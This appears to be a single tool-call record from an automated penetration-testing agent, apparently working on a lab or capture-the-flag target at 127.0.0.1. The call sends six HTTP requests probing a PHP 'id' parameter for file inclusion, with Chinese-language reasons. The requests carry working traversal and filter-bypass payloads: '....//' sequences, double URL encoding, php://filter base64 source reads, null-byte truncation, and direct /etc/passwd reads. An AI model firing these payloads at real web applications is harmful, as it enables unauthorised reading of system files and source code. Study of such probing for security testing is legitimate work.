# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"id_nonexistent_baseline","params":{"max-body-size":600,"packet":"GET /post.php?id=nonexistent.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"失败基线：不存在的文章，对比拦截与不存在是否同形","tool_name":"do_http_request"},{"identifier":"id_dotdot_mixed","params":{"max-body-size":600,"packet":"GET /post.php?id=....//....//....//....//etc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"....// 滤器绕过探测","tool_name":"do_http_request"},{"identifier":"id_double_encoded","params":{"max-body-size":600,"packet":"GET /post.php?id=..%252f..%252f..%252f..%252fetc%252fpasswd HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"双重 URL 编码绕过探测","tool_name":"do_http_request"},{"identifier":"id_phpfilter_index","params":{"max-body-size":600,"packet":"GET /post.php?id=php://filter/convert.base64-encode/resource=index.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"php://filter 相对路径读源码","tool_name":"do_http_request"},{"identifier":"id_nullbyte","params":{"max-body-size":600,"packet":"GET /post.php?id=../../../../etc/passwd%00 HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"null byte 截断探测","tool_name":"do_http_request"},{"identifier":"id_abs_index","params":{"max-body-size":600,"packet":"GET /post.php?id=/etc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"绝对路径 /etc/passwd 探测","tool_name":"do_http_request"}],"identifier":"probe_filter_behavior"}
```

